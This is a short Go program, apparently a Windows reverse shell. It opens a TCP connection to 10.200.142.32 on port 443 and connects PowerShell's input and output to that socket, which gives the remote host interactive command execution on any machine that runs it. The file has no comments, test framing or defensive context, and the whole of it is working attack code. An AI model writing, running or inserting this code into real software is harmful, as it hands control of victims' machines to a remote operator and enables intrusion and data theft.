package main

import (
	"net"
	"os/exec"
)

func main() {
	c, _ := net.Dial("tcp", "10.200.142.32:443")
	cmd := exec.Command("powershell")
	cmd.Stdin = c
	cmd.Stdout = c
	cmd.Stderr = c
	cmd.Run()
}
